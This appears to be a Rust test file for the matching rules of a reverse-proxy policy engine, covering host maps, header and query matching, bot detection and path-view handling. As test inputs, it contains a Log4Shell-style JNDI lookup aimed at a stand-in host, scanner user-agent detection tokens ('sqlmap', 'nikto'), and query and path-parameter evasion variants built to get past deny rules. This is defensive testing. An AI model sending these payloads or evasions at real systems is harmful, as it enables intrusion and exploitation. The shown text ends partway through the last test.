use anvil_config::schema::Match;
use anvil_config::{DataSet, RawEntry, RawFile, parse_str};
use anvil_policy::{
    CompiledList, Data, EvalState, Host, HostMap, Matcher, NormalizedPath, RequestFacts,
    compile_data,
};
use http::{HeaderMap, HeaderValue, Method};
use std::collections::BTreeMap;
use std::net::IpAddr;
use std::path::{Path, PathBuf};

fn h(s: &str) -> Host {
    Host::parse(s).unwrap()
}

fn raw(lines: &[(&str, Option<&str>)]) -> RawFile {
    RawFile {
        path: PathBuf::from("data.txt"),
        entries: lines
            .iter()
            .enumerate()
            .map(|(i, (k, v))| RawEntry {
                line: i + 1,
                key: (*k).to_string(),
                value: v.map(str::to_string),
            })
            .collect(),
    }
}

type MapSpec<'a> = (&'a str, &'a str, &'a [(&'a str, &'a str)]);

/// maps: (name, "exact"|"suffix", entries); lists: (name, "host"|"cidr"|"string", keys)
fn build(
    maps: &[MapSpec],
    lists: &[(&str, &str, &[&str])],
) -> Result<Data, Vec<anvil_config::Diagnostic>> {
    let mut toml = String::new();
    let mut ds = DataSet::default();
    for (name, kind, entries) in maps {
        toml += &format!("[maps.{name}]\nfile = \"{name}.map\"\nmatch = \"{kind}\"\n");
        let lines: Vec<_> = entries.iter().map(|(k, v)| (*k, Some(*v))).collect();
        ds.maps.insert((*name).to_string(), raw(&lines));
    }
    for (name, kind, keys) in lists {
        toml += &format!("[lists.{name}]\nfile = \"{name}.list\"\nkind = \"{kind}\"\n");
        let lines: Vec<_> = keys.iter().map(|k| (*k, None)).collect();
        ds.lists.insert((*name).to_string(), raw(&lines));
    }
    toml += "[[listeners]]\nname = \"l\"\nbind = [\"0.0.0.0:80\"]\n";
    let cfg = parse_str(&toml, Path::new("t.toml")).unwrap();
    compile_data(&cfg, &ds)
}

fn host_map_suffix(entries: &[(&str, &str)]) -> HostMap {
    build(&[("m", "suffix", entries)], &[])
        .unwrap()
        .maps
        .remove("m")
        .unwrap()
}

fn m(src: &str) -> Match {
    toml::from_str(src).unwrap()
}

fn compile(src: &str, data: &Data) -> Result<Matcher, Vec<anvil_config::Diagnostic>> {
    Matcher::compile(&m(src), data, "test rule")
}

struct Req {
    method: Method,
    host: Host,
    path: NormalizedPath,
    query: Option<String>,
    headers: HeaderMap,
    peer: IpAddr,
}

impl Req {
    fn new(method: &str, path: &str) -> Req {
        Req {
            method: method.parse().unwrap(),
            host: h("example.com"),
            path: NormalizedPath::parse(path).unwrap(),
            query: None,
            headers: HeaderMap::new(),
            peer: "10.0.0.1".parse().unwrap(),
        }
    }
    fn eval(&self, matcher: &Matcher, data: &Data) -> bool {
        let state = EvalState {
            client_ip: self.peer,
            vars: BTreeMap::new(),
        };
        self.eval_with(matcher, data, &state)
    }
    fn eval_view(&self, matcher: &Matcher, data: &Data, view: &str) -> bool {
        let state = EvalState {
            client_ip: self.peer,
            vars: BTreeMap::new(),
        };
        let facts = RequestFacts {
            method: &self.method,
            host: &self.host,
            path: &self.path,
            query: self.query.as_deref(),
            headers: &self.headers,
            peer_ip: self.peer,
        };
        matcher.matches_view(view, &facts, &state, data)
    }
    fn eval_with(&self, matcher: &Matcher, data: &Data, state: &EvalState) -> bool {
        let facts = RequestFacts {
            method: &self.method,
            host: &self.host,
            path: &self.path,
            query: self.query.as_deref(),
            headers: &self.headers,
            peer_ip: self.peer,
        };
        matcher.matches(&facts, state, data)
    }
}

#[test]
fn suffix_map_respects_label_boundary() {
    let m = host_map_suffix(&[("appstack.example", "nvm"), (".only-sub.com", "sub")]);
    assert_eq!(m.lookup(&h("appstack.example")), Some("nvm"));
    assert_eq!(m.lookup(&h("a.b.appstack.example")), Some("nvm"));
    assert_eq!(m.lookup(&h("evilappstack.example")), None);
    assert_eq!(m.lookup(&h("only-sub.com")), None);
    assert_eq!(m.lookup(&h("x.only-sub.com")), Some("sub"));
}

#[test]
fn longest_suffix_wins() {
    let m = host_map_suffix(&[("example.com", "a"), ("api.example.com", "b")]);
    assert_eq!(m.lookup(&h("x.api.example.com")), Some("b"));
    assert_eq!(m.lookup(&h("x.example.com")), Some("a"));
    assert_eq!(m.len(), 2);
}

#[test]
fn exact_map_is_normalized_hash_lookup() {
    let d = build(&[("m", "exact", &[("A.com:8080", "s1")])], &[]).unwrap();
    assert_eq!(d.maps["m"].lookup(&h("a.com")), Some("s1"));
    assert_eq!(d.maps["m"].lookup(&h("x.a.com")), None);
}

#[test]
fn duplicate_map_key_reports_both_lines() {
    let errs = build(&[("m", "exact", &[("A.com", "s1"), ("a.com.", "s2")])], &[]).unwrap_err();
    assert_eq!(errs.len(), 1);
    assert!(errs[0].message.contains("line 1"), "{}", errs[0].message);
    assert!(errs[0].message.contains("line 2"), "{}", errs[0].message);
    assert_eq!(errs[0].file, PathBuf::from("data.txt"));
}

#[test]
fn bad_map_and_list_entries_carry_file_and_line() {
    let errs = build(
        &[("m", "exact", &[("ok.com", "s"), ("bad host", "s")])],
        &[("l", "cidr", &["10.0.0.0/8", "nonsense"])],
    )
    .unwrap_err();
    assert_eq!(errs.len(), 2);
    assert!(
        errs.iter()
            .all(|e| e.file.as_path() == Path::new("data.txt") && e.line == Some(2))
    );
}

#[test]
fn lists_compile_by_kind() {
    let d = build(
        &[],
        &[
            ("hosts", "host", &["A.com", "b.com"]),
            ("nets", "cidr", &["10.0.0.0/8", "1.2.3.4"]),
            ("strs", "string", &["x", "y"]),
        ],
    )
    .unwrap();
    match &d.lists["hosts"] {
        CompiledList::Hosts(s) => assert!(s.contains(&h("a.com")) && s.len() == 2),
        _ => panic!("kind"),
    }
    match &d.lists["nets"] {
        CompiledList::Cidrs(v) => assert_eq!(v.len(), 2),
        _ => panic!("kind"),
    }
    match &d.lists["strs"] {
        CompiledList::Strings(s) => assert!(s.contains("x")),
        _ => panic!("kind"),
    }
}

#[test]
fn header_contains_any_is_case_insensitive() {
    let d = Data::default();
    let mt = compile(
        r#"header = { name = "User-Agent", contains_any = ["googlebot"] }"#,
        &d,
    )
    .unwrap();
    let mut r = Req::new("GET", "/");
    r.headers.insert(
        "user-agent",
        HeaderValue::from_static("Mozilla (GoogleBot/2.1)"),
    );
    assert!(r.eval(&mt, &d));
    r.headers
        .insert("user-agent", HeaderValue::from_static("curl"));
    assert!(!r.eval(&mt, &d));
}

#[test]
fn header_exact_regex_present_and_multivalue() {
    let d = Data::default();
    let mut r = Req::new("GET", "/");
    r.headers.append("x-a", HeaderValue::from_static("one"));
    r.headers.append("x-a", HeaderValue::from_static("Two"));
    r.headers
        .insert("x-bin", HeaderValue::from_bytes(&[0xff, 0xfe]).unwrap());
    let exact = compile(r#"header = { name = "X-A", exact = "Two" }"#, &d).unwrap();
    assert!(r.eval(&exact, &d));
    let exact_case = compile(r#"header = { name = "X-A", exact = "two" }"#, &d).unwrap();
    assert!(!r.eval(&exact_case, &d));
    let re = compile(r#"header = { name = "X-A", regex = "^on" }"#, &d).unwrap();
    assert!(r.eval(&re, &d));
    let present = compile(r#"header = { name = "X-A", present = true }"#, &d).unwrap();
    assert!(r.eval(&present, &d));
    let absent = compile(r#"header = { name = "X-Z", present = false }"#, &d).unwrap();
    assert!(r.eval(&absent, &d));
    // Values are matched as bytes, so one that is not UTF-8 is still seen.
    let bin = compile(r#"header = { name = "X-Bin", regex = "" }"#, &d).unwrap();
    assert!(r.eval(&bin, &d));
}

#[test]
fn src_ip_uses_client_ip_from_state() {
    let d = build(&[], &[("cf", "cidr", &["173.245.48.0/20"])]).unwrap();
    let mt = compile(r#"src_ip = "@cf""#, &d).unwrap();
    let mut r = Req::new("GET", "/");
    r.peer = "173.245.48.1".parse().unwrap();
    let state = EvalState {
        client_ip: "8.8.8.8".parse().unwrap(),
        vars: BTreeMap::new(),
    };
    assert!(!r.eval_with(&mt, &d, &state));
    assert!(r.eval(&mt, &d));
    let inline = compile(r#"src_ip = ["8.8.8.0/24"]"#, &d).unwrap();
    assert!(r.eval_with(&inline, &d, &state));
}

#[test]
fn regex_over_limit_is_rejected() {
    let d = Data::default();
    let src = format!("path = {{ regex = \"{}\" }}", "a".repeat(1025));
    let errs = compile(&src, &d).unwrap_err();
    assert!(errs[0].message.contains("1024"), "{}", errs[0].message);
    assert!(errs[0].message.contains("test rule"));
    let ok = format!("path = {{ regex = \"{}\" }}", "a".repeat(1024));
    assert!(compile(&ok, &d).is_ok());
}

#[test]
fn unknown_list_name_is_rejected() {
    let d = Data::default();
    let errs = compile(r#"host = "@nope""#, &d).unwrap_err();
    assert!(errs[0].message.contains("nope"));
}

#[test]
fn any_all_not_compose() {
    let d = Data::default();
    let mt = compile(
        r#"any = [{ path = "/a" }, { path = "/b" }]
not = { method = "POST" }"#,
        &d,
    )
    .unwrap();
    assert!(Req::new("GET", "/b").eval(&mt, &d));
    assert!(!Req::new("POST", "/b").eval(&mt, &d));
    assert!(!Req::new("GET", "/c").eval(&mt, &d));
    let all = compile(
        r#"all = [{ path = { prefix = "/a" } }, { method = ["GET", "HEAD"] }]"#,
        &d,
    )
    .unwrap();
    assert!(Req::new("HEAD", "/a/x").eval(&all, &d));
    assert!(!Req::new("POST", "/a/x").eval(&all, &d));
}

#[test]
fn empty_match_matches_everything() {
    let d = Data::default();
    let mt = compile("", &d).unwrap();
    assert!(mt.is_match_all());
    assert!(Req::new("GET", "/").eval(&mt, &d));
    assert!(!compile(r#"path = "/a""#, &d).unwrap().is_match_all());
}

#[test]
fn path_uses_decoded_and_regex_runs_on_decoded() {
    let d = Data::default();
    let r = Req::new("GET", "/a%20b");
    assert!(r.eval(&compile(r#"path = "/a b""#, &d).unwrap(), &d));
    assert!(r.eval(&compile(r#"path = { prefix = "/a " }"#, &d).unwrap(), &d));
    assert!(r.eval(&compile(r#"path = { regex = "a b$" }"#, &d).unwrap(), &d));
}

#[test]
fn host_forms() {
    let d = build(
        &[("sites", "suffix", &[("appstack.example", "nvm")])],
        &[("mine", "host", &["a.com"])],
    )
    .unwrap();
    let mut r = Req::new("GET", "/");
    r.host = h("www.appstack.example");
    assert!(r.eval(&compile(r#"host = { map = "sites" }"#, &d).unwrap(), &d));
    assert!(r.eval(
        &compile(r#"host = { suffix = "appstack.example" }"#, &d).unwrap(),
        &d
    ));
    assert!(!r.eval(&compile(r#"host = "appstack.example""#, &d).unwrap(), &d));
    r.host = h("a.com");
    assert!(r.eval(&compile(r#"host = "@mine""#, &d).unwrap(), &d));
    assert!(r.eval(&compile(r#"host = "A.com:443""#, &d).unwrap(), &d));
    r.host = h("evila.com");
    assert!(!r.eval(&compile(r#"host = { suffix = "a.com" }"#, &d).unwrap(), &d));
}

#[test]
fn query_decoded_once_before_matching() {
    let d = Data::default();
    let deny = compile(r#"query = { param = "debug", exact = "1" }"#, &d).unwrap();
    let mut r = Req::new("GET", "/");
    for q in [
        "debug=1",
        "debug=%31",
        "de%62ug=1",
        "x=0&debug=0&debug=1",
        "debug=1&debug=0",
    ] {
        r.query = Some(q.to_string());
        assert!(r.eval(&deny, &d), "{q} must match");
    }
    // Decoded exactly once: %2531 decodes to the literal "%31", not "1".
    for q in ["debug=%2531", "debug=2", "debug=%3", "debug=", "debugx=1"] {
        r.query = Some(q.to_string());
        assert!(!r.eval(&deny, &d), "{q} must not match");
    }
    // '+' is a space, as form-encoded queries (PHP and most frameworks) read it.
    let spaced = compile(r#"query = { param = "q", exact = "a b" }"#, &d).unwrap();
    for q in ["q=a+b", "q=a%20b", "q=a b"] {
        r.query = Some(q.to_string());
        assert!(r.eval(&spaced, &d), "{q} must match");
    }
    // ';' separates pairs too (Rack, Perl CGI, older Python).
    for q in ["debug=0;debug=1", "a=b;debug=1"] {
        r.query = Some(q.to_string());
        assert!(r.eval(&deny, &d), "{q} must match");
    }
    // PHP name folding: '.', ' ' become '_', leading spaces and [..] dropped.
    let php = compile(r#"query = { param = "de_bug", exact = "1" }"#, &d).unwrap();
    for q in [
        "de.bug=1",
        "de%20bug=1",
        "de+bug=1",
        "de_bug[]=1",
        "%20de_bug=1",
    ] {
        r.query = Some(q.to_string());
        assert!(r.eval(&php, &d), "{q} must match");
    }
    r.query = Some("debug[]=1&debug[x]=2".to_string());
    assert!(r.eval(&deny, &d), "array form must match");
    // Hex case, %2B as a literal plus, high bytes stay bytes, lone % stays literal.
    for (rule, q, want) in [
        (r#"query = { param = "z", exact = "z" }"#, "z=%7a", true),
        (r#"query = { param = "z", exact = "z" }"#, "z=%7A", true),
        (r#"query = { param = "p", exact = "a+b" }"#, "p=a%2Bb", true),
        (r#"query = { param = "p", exact = "a+b" }"#, "p=a+b", false),
        (
            r#"query = { param = "debug", exact = "1" }"#,
            "debug=%C0%B1",
            false,
        ),
        (r#"query = { param = "t", exact = "%" }"#, "t=%", true),
        (r#"query = { param = "t", exact = "%3" }"#, "t=%3", true),
    ] {
        r.query = Some(q.to_string());
        assert_eq!(
            r.eval(&compile(rule, &d).unwrap(), &d),
            want,
            "{rule} vs {q}"
        );
    }
    // Empty pairs are skipped; a bare name has the empty value.
    r.query = Some("&&debug&".to_string());
    assert!(r.eval(&present_rule(&d, true), &d));
    assert!(!r.eval(&deny, &d));
    // present = false holds only when no copy exists in any form.
    for q in ["x=1", ""] {
        r.query = Some(q.to_string());
        assert!(r.eval(&present_rule(&d, false), &d), "{q:?}");
    }
    for q in ["debug=", "de%62ug=1", "x=1&debug[]=2"] {
        r.query = Some(q.to_string());
        assert!(!r.eval(&present_rule(&d, false), &d), "{q}");
    }
    // Present also sees encoded names.
    let present = compile(r#"query = { param = "debug", present = true }"#, &d).unwrap();
    r.query = Some("de%62ug".to_string());
    assert!(r.eval(&present, &d));
}

fn present_rule(d: &Data, b: bool) -> Matcher {
    compile(
        &format!(r#"query = {{ param = "debug", present = {b} }}"#),
        d,
    )
    .unwrap()
}

#[test]
fn query_exact_with_escape_rejected() {
    let d = Data::default();
    let err = compile(r#"query = { param = "b", exact = "%41" }"#, &d).unwrap_err();
    assert!(format!("{err:?}").contains("compared decoded"), "{err:?}");
}

#[test]
fn query_and_var() {
    let d = Data::default();
    let mut r = Req::new("GET", "/");
    r.query = Some("a=1&b=%41&a=2&flag".to_string());
    assert!(r.eval(
        &compile(r#"query = { param = "a", exact = "1" }"#, &d).unwrap(),
        &d
    ));
    // Any copy of a repeated parameter can match (a=1&a=2 matches both).
    assert!(r.eval(
        &compile(r#"query = { param = "a", exact = "2" }"#, &d).unwrap(),
        &d
    ));
    assert!(!r.eval(
        &compile(r#"query = { param = "a", exact = "3" }"#, &d).unwrap(),
        &d
    ));
    // Values are percent-decoded once before comparison.
    assert!(r.eval(
        &compile(r#"query = { param = "b", exact = "A" }"#, &d).unwrap(),
        &d
    ));
    assert!(r.eval(
        &compile(r#"query = { param = "flag", present = true }"#, &d).unwrap(),
        &d
    ));
    assert!(r.eval(
        &compile(r#"query = { param = "zz", present = false }"#, &d).unwrap(),
        &d
    ));
    let mut state = EvalState {
        client_ip: r.peer,
        vars: BTreeMap::new(),
    };
    let v = compile(r#"var = { name = "bot", equals = "yes" }"#, &d).unwrap();
    assert!(!r.eval_with(&v, &d, &state));
    state.vars.insert("bot".into(), "yes".into());
    assert!(r.eval_with(&v, &d, &state));
}

#[test]
fn matcher_equality_is_structural_and_regex_by_pattern() {
    let d = Data::default();
    let a = compile(r#"path = { regex = "^/x" }"#, &d).unwrap();
    let b = compile(r#"path = { regex = "^/x" }"#, &d).unwrap();
    let c = compile(r#"path = { regex = "^/y" }"#, &d).unwrap();
    assert!(a == b && a != c);
}

#[test]
fn non_ascii_utf8_header_values_still_match() {
    let d = Data::default();
    let mut r = Req::new("GET", "/");
    r.headers.insert(
        "user-agent",
        HeaderValue::from_bytes("sqlmap é".as_bytes()).unwrap(),
    );
    let c = compile(
        r#"header = { name = "User-Agent", contains = "sqlmap" }"#,
        &d,
    )
    .unwrap();
    assert!(r.eval(&c, &d));
    let ca = compile(
        r#"header = { name = "User-Agent", contains_any = ["SQLMAP"] }"#,
        &d,
    )
    .unwrap();
    assert!(r.eval(&ca, &d));
    let re = compile(r#"header = { name = "User-Agent", regex = "é$" }"#, &d).unwrap();
    assert!(r.eval(&re, &d));
}

#[test]
fn header_and_query_need_exactly_one_test() {
    let d = Data::default();
    for src in [
        r#"header = { name = "X-Admin" }"#,
        r#"header = { name = "X-Admin", exact = "a", present = true }"#,
        r#"query = { param = "a" }"#,
        r#"query = { param = "a", exact = "1", present = true }"#,
    ] {
        let errs = compile(src, &d).unwrap_err();
        assert_eq!(errs.len(), 1, "{src}");
        let msg = &errs[0].message;
        assert!(
            msg.contains("test rule") && msg.contains("exactly one"),
            "{msg}"
        );
        assert!(msg.contains("X-Admin") || msg.contains("\"a\""), "{msg}");
    }
}

// ---- bot matcher ----

fn bot_req(ua: Option<&str>) -> Req {
    let mut r = Req::new("GET", "/");
    if let Some(ua) = ua {
        r.headers
            .insert("user-agent", HeaderValue::from_str(ua).unwrap());
    }
    r
}

/// Data compiled from a config whose `[x402]` points at the given bot list files.
fn bot_data(replace: Option<&[&str]>, extra: Option<&[&str]>) -> Data {
    let mut toml = String::from(
        "[x402]\npay_to = \"0x0000000000000000000000000000000000000001\"\nfacilitator = \"https://facilitator.invalid\"\n",
    );
    let mut ds = DataSet::default();
    if let Some(keys) = replace {
        toml += "bot_list = \"bots.list\"\n";
        let lines: Vec<_> = keys.iter().map(|k| (*k, None)).collect();
        ds.bot_list = Some(raw(&lines));
    }
    if let Some(keys) = extra {
        toml += "bot_list_extra = \"extra.list\"\n";
        let lines: Vec<_> = keys.iter().map(|k| (*k, None)).collect();
        ds.bot_list_extra = Some(raw(&lines));
    }
    toml += "[[listeners]]\nname = \"l\"\nbind = [\"0.0.0.0:80\"]\n";
    let cfg = parse_str(&toml, Path::new("t.toml")).unwrap();
    compile_data(&cfg, &ds).unwrap()
}

#[test]
fn bot_matches_builtin_tokens() {
    // Regression: dropping a named token from the built-in list in bots.rs
    // (for example "facebookexternalhit", "chatgpt-user" or "bytespider", which
    // the generic "bot" token does not cover) makes that agent pass as a person.
    let data = build(&[], &[]).unwrap();
    let mt = compile("bot = true", &data).unwrap();
    for ua in [
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0 AppleWebKit/537.36 (compatible; GPTBot/1.1)",
        "Mozilla/5.0 (compatible; ClaudeBot/1.0)",
        "CCBot/2.0 (https://commoncrawl.org/faq/)",
        "Mozilla/5.0 (X11; Linux x86_64) HeadlessChrome/120.0 Safari/537.36",
        "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)",
        "Mozilla/5.0 (compatible; ChatGPT-User/1.0)",
        "Mozilla/5.0 (Linux; Android 5.0) AppleWebKit/537.36 Bytespider",
        "Mozilla/5.0 (compatible; Meta-ExternalAgent/1.1)",
    ] {
        assert!(bot_req(Some(ua)).eval(&mt, &data), "{ua}");
    }
    let not = compile("bot = false", &data).unwrap();
    assert!(!bot_req(Some("GPTBot/1.1")).eval(&not, &data));
    assert!(bot_req(Some("Mozilla/5.0 Safari")).eval(&not, &data));
}

#[test]
fn bot_ignores_browsers_and_libraries() {
    // Regression: adding "curl", "python" or "go-http-client" to the built-in
    // list charges internal integrations (design 4.1).
    let data = build(&[], &[]).unwrap();
    let mt = compile("bot = true", &data).unwrap();
    for ua in [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        "curl/8.4.0",
        "python-requests/2.31.0",
        "Go-http-client/1.1",
        "okhttp/4.12.0",
        "Wget/1.21",
    ] {
        assert!(!bot_req(Some(ua)).eval(&mt, &data), "{ua}");
    }
}

#[test]
fn no_user_agent_not_bot() {
    // Regression: treating a missing User-Agent as a bot charges health checks
    // and bare clients.
    let data = build(&[], &[]).unwrap();
    let mt = compile("bot = true", &data).unwrap();
    assert!(!bot_req(None).eval(&mt, &data));
    let not = compile("bot = false", &data).unwrap();
    assert!(bot_req(None).eval(&not, &data));
}

#[test]
fn bot_list_replace_and_extra() {
    // Regression: bot_list ignored (built-ins still match) or bot_list_extra
    // replacing instead of adding.
    let replaced = bot_data(Some(&["MyCrawl"]), None);
    let mt = compile("bot = true", &replaced).unwrap();
    assert!(bot_req(Some("xx MYCRAWL/1")).eval(&mt, &replaced));
    assert!(!bot_req(Some("GPTBot/1.1")).eval(&mt, &replaced));

    let extended = bot_data(None, Some(&["MyCrawl"]));
    let mt = compile("bot = true", &extended).unwrap();
    assert!(bot_req(Some("xx mycrawl/1")).eval(&mt, &extended));
    assert!(bot_req(Some("GPTBot/1.1")).eval(&mt, &extended));
}

#[test]
fn empty_bot_list_is_an_error() {
    // Regression: a bot_list file with no tokens compiled to an empty list, so no agent was
    // ever a bot and nothing was ever charged.
    let toml = "[x402]\npay_to = \"0x0000000000000000000000000000000000000001\"\nfacilitator = \"https://facilitator.invalid\"\nbot_list = \"bots.list\"\n[[listeners]]\nname = \"l\"\nbind = [\"0.0.0.0:80\"]\n";
    let cfg = parse_str(toml, Path::new("t.toml")).unwrap();
    let ds = DataSet {
        bot_list: Some(raw(&[])),
        ..DataSet::default()
    };
    let e = compile_data(&cfg, &ds).expect_err("an empty bot_list must not compile");
    assert!(e[0].message.contains("no tokens"), "{e:?}");
}

/// One view per evaluation: `matches` reads the path as received, `matches_view` the
/// view it is given. The policy compares the two (see `tests/eval.rs`).
#[test]
fn path_matchers_read_one_view_per_evaluation() {
    let d = Data::default();
    let prefix = compile(r#"path = { prefix = "/manager/" }"#, &d).unwrap();
    let exact = compile(r#"path = "/actuator/env""#, &d).unwrap();
    let regex = compile(r#"path = { regex = "^/manager/html$" }"#, &d).unwrap();
    let not = compile(r#"not = { path = { prefix = "/manager/" } }"#, &d).unwrap();
    for p in ["/manager;x/html", "/manager;/html", "/manager;x;y/html"] {
        let r = Req::new("GET", p);
        let u = r.path.unparamed().unwrap();
        assert_eq!(u, "/manager/html", "{p}");
        assert!(!r.eval(&prefix, &d), "prefix {p} as received");
        assert!(r.eval_view(&prefix, &d, u), "prefix {p} unparamed");
        assert!(!r.eval(&regex, &d), "regex {p} as received");
        assert!(r.eval_view(&regex, &d, u), "regex {p} unparamed");
        assert!(r.eval(&not, &d), "not {p} as received");
        assert!(!r.eval_view(&not, &d, u), "not {p} unparamed");
    }
    for p in ["/actuator/env;", "/actuator/env;x=1", "/actuator;a;b/env;c"] {
        let r = Req::new("GET", p);
        assert!(!r.eval(&exact, &d), "exact {p}");
        assert!(r.eval_view(&exact, &d, r.path.unparamed().unwrap()), "{p}");
    }
    // The as-received view keeps `;`, so a rule written with one still matches it.
    let with_param = compile(r#"path = { prefix = "/a;v=1/" }"#, &d).unwrap();
    assert!(Req::new("GET", "/a;v=1/b").eval(&with_param, &d));
    let rx = compile(r#"path = { regex = ";jsessionid=" }"#, &d).unwrap();
    assert!(Req::new("GET", "/a;jsessionid=1/b").eval(&rx, &d));
    // Without `;` there is one view.
    let r = Req::new("GET", "/manager/html");
    assert!(r.path.unparamed().is_none());
    assert!(r.eval(&prefix, &d) && !r.eval(&not, &d));
}

/// A non-UTF-8 byte must not hide a header value from a deny rule.
#[test]
fn header_with_non_utf8_byte_still_matches() {
    let d = Data::default();
    let mut r = Req::new("GET", "/");
    r.headers.insert(
        "user-agent",
        HeaderValue::from_bytes(b"SQLMap/1.0 \xff").unwrap(),
    );
    let contains = compile(
        r#"header = { name = "User-Agent", contains = "sqlmap" }"#,
        &d,
    )
    .unwrap();
    assert!(r.eval(&contains, &d));
    let any = compile(
        r#"header = { name = "User-Agent", contains_any = ["nikto", "SQLMAP"] }"#,
        &d,
    )
    .unwrap();
    assert!(r.eval(&any, &d));
    let rx = compile(
        r#"header = { name = "User-Agent", regex = "^SQLMap/" }"#,
        &d,
    )
    .unwrap();
    assert!(r.eval(&rx, &d));
    let rx_i = compile(
        r#"header = { name = "User-Agent", regex = "(?i)sqlmap" }"#,
        &d,
    )
    .unwrap();
    assert!(r.eval(&rx_i, &d));
    // `not` of a matching header is false, so a negated allow cannot be dodged either.
    let not = compile(
        r#"not = { header = { name = "User-Agent", contains = "sqlmap" } }"#,
        &d,
    )
    .unwrap();
    assert!(!r.eval(&not, &d));

    // Exact compares every byte, with case.
    r.headers
        .insert("x-a", HeaderValue::from_bytes(b"tok\xfe").unwrap());
    r.headers.append("x-a", HeaderValue::from_static("tok"));
    let exact = compile(r#"header = { name = "X-A", exact = "tok" }"#, &d).unwrap();
    assert!(r.eval(&exact, &d));
    r.headers
        .insert("x-a", HeaderValue::from_bytes(b"tok\xfe").unwrap());
    assert!(!r.eval(&exact, &d));
}

#[test]
fn header_byte_matching_folds_ascii_case_only() {
    let d = Data::default();
    let mut r = Req::new("GET", "/");
    // 0xC9 is not an ASCII letter: it is never folded to 0xE9.
    r.headers
        .insert("x-a", HeaderValue::from_bytes(b"ABC\xc9").unwrap());
    let c = compile(r#"header = { name = "X-A", contains = "abc" }"#, &d).unwrap();
    assert!(r.eval(&c, &d));
    let rx = compile(r#"header = { name = "X-A", regex = "^ABC" }"#, &d).unwrap();
    assert!(r.eval(&rx, &d));
    // A value that is not UTF-8 is also tested with each invalid byte as U+FFFD, so
    // `.` covers it even though Unicode-mode `.` never matches a lone invalid byte.
    let dot = compile(r#"header = { name = "X-A", regex = "^ABC.$" }"#, &d).unwrap();
    assert!(r.eval(&dot, &d));
    let any_byte = compile(r#"header = { name = "X-A", regex = "^ABC(?-u:.)$" }"#, &d).unwrap();
    assert!(r.eval(&any_byte, &d));
    r.headers
        .insert("x-a", HeaderValue::from_bytes("ABCé".as_bytes()).unwrap());
    assert!(r.eval(&dot, &d));
    let word = compile(r#"header = { name = "X-A", regex = "^\\w+$" }"#, &d).unwrap();
    assert!(r.eval(&word, &d));
}

#[test]
fn header_regex_keeps_compile_limits() {
    let d = Data::default();
    let long = format!(
        r#"header = {{ name = "X-A", regex = "{}" }}"#,
        "a".repeat(1025)
    );
    let errs = compile(&long, &d).unwrap_err();
    assert!(errs[0].message.contains("1024"), "{}", errs[0].message);
    assert!(errs[0].message.contains("test rule"));
    let ok = format!(
        r#"header = {{ name = "X-A", regex = "{}" }}"#,
        "a".repeat(1024)
    );
    assert!(compile(&ok, &d).is_ok());
    // The compiled size limit applies as for path regexes.
    let big = r#"header = { name = "X-A", regex = "\\w{1000}\\w{1000}\\w{1000}" }"#;
    let errs = compile(big, &d).unwrap_err();
    assert!(errs[0].message.contains("bad regex"), "{}", errs[0].message);
    let big_path = r#"path = { regex = "\\w{1000}\\w{1000}\\w{1000}" }"#;
    assert!(compile(big_path, &d).is_err());
    let bad = compile(r#"header = { name = "X-A", regex = "(" }"#, &d).unwrap_err();
    assert!(bad[0].message.contains("bad regex"), "{}", bad[0].message);
}

/// Regression: a refused regex compared against a credential header is quoted back in
/// the error, which reaches logs and terminals. No error names the pattern.
#[test]
fn regex_errors_never_quote_the_pattern() {
    let d = Data::default();
    for (src, kind) in [
        (
            r#"header = { name = "Authorization", regex = "^Bearer s3cr3tvalue(x{1000}){1000}$" }"#,
            "compiles",
        ),
        (
            r#"header = { name = "Authorization", regex = "^Bearer s3cr3tvalue(" }"#,
            "unclosed group",
        ),
        (
            r#"path = { regex = "^/s3cr3tvalue(x{1000}){1000}$" }"#,
            "compiles",
        ),
        (
            r#"path = { regex = "^/s3cr3tvalue[" }"#,
            "unclosed character class",
        ),
    ] {
        let errs = compile(src, &d).unwrap_err();
        let m = &errs[0].message;
        assert!(!m.contains("s3cr3tvalue"), "{src}: {m}");
        assert!(m.contains("bad regex"), "{src}: {m}");
        assert!(m.contains(kind), "{src}: {m}");
    }
    for e in [
        anvil_policy::check_header_regex("^Bearer s3cr3tvalue(x{1000}){1000}$").unwrap_err(),
        anvil_policy::check_path_regex("^s3cr3tvalue(").unwrap_err(),
        anvil_policy::check_replace_header("^s3cr3tvalue(", "").unwrap_err(),
        anvil_policy::check_replace_header("^(a)$", "s3cr3tvalue=${2}").unwrap_err(),
        anvil_policy::check_replace_header("^(a)$", "s3cr3tvalue=\\1").unwrap_err(),
    ] {
        assert!(!e.contains("s3cr3tvalue"), "{e}");
    }
}

#[test]
fn header_empty_needle_matches_any_value() {
    let d = Data::default();
    let mut r = Req::new("GET", "/");
    r.headers
        .insert("x-a", HeaderValue::from_bytes(b"\xff").unwrap());
    let c = compile(r#"header = { name = "X-A", contains = "" }"#, &d).unwrap();
    assert!(r.eval(&c, &d));
    let ca = compile(r#"header = { name = "X-A", contains_any = [""] }"#, &d).unwrap();
    assert!(r.eval(&ca, &d));
    r.headers.insert("x-a", HeaderValue::from_static(""));
    assert!(r.eval(&c, &d));
    let e = compile(r#"header = { name = "X-A", exact = "" }"#, &d).unwrap();
    assert!(r.eval(&e, &d));
}

/// Log4Shell-style probe with one invalid byte inside the part `.*` must cover.
#[test]
fn header_regex_dot_spans_an_invalid_byte() {
    let d = Data::default();
    let mut r = Req::new("GET", "/");
    r.headers.insert(
        "x-api-version",
        HeaderValue::from_bytes(b"${jndi:ldap://evil.example/a\xff}").unwrap(),
    );
    let jndi = compile(
        r#"header = { name = "X-Api-Version", regex = '\$\{jndi:.*\}' }"#,
        &d,
    )
    .unwrap();
    assert!(r.eval(&jndi, &d));
    for rx in [r#"[^}]+\}$"#, r#"jndi:\S+$"#, r#"/a\D\}$"#] {
        let m = compile(
            &format!(r#"header = {{ name = "X-Api-Version", regex = '{rx}' }}"#),
            &d,
        )
        .unwrap();
        assert!(r.eval(&m, &d), "{rx}");
    }
    let not = compile(
        r#"not = { header = { name = "X-Api-Version", regex = '\$\{jndi:.*\}' } }"#,
        &d,
    )
    .unwrap();
    assert!(!r.eval(&not, &d));
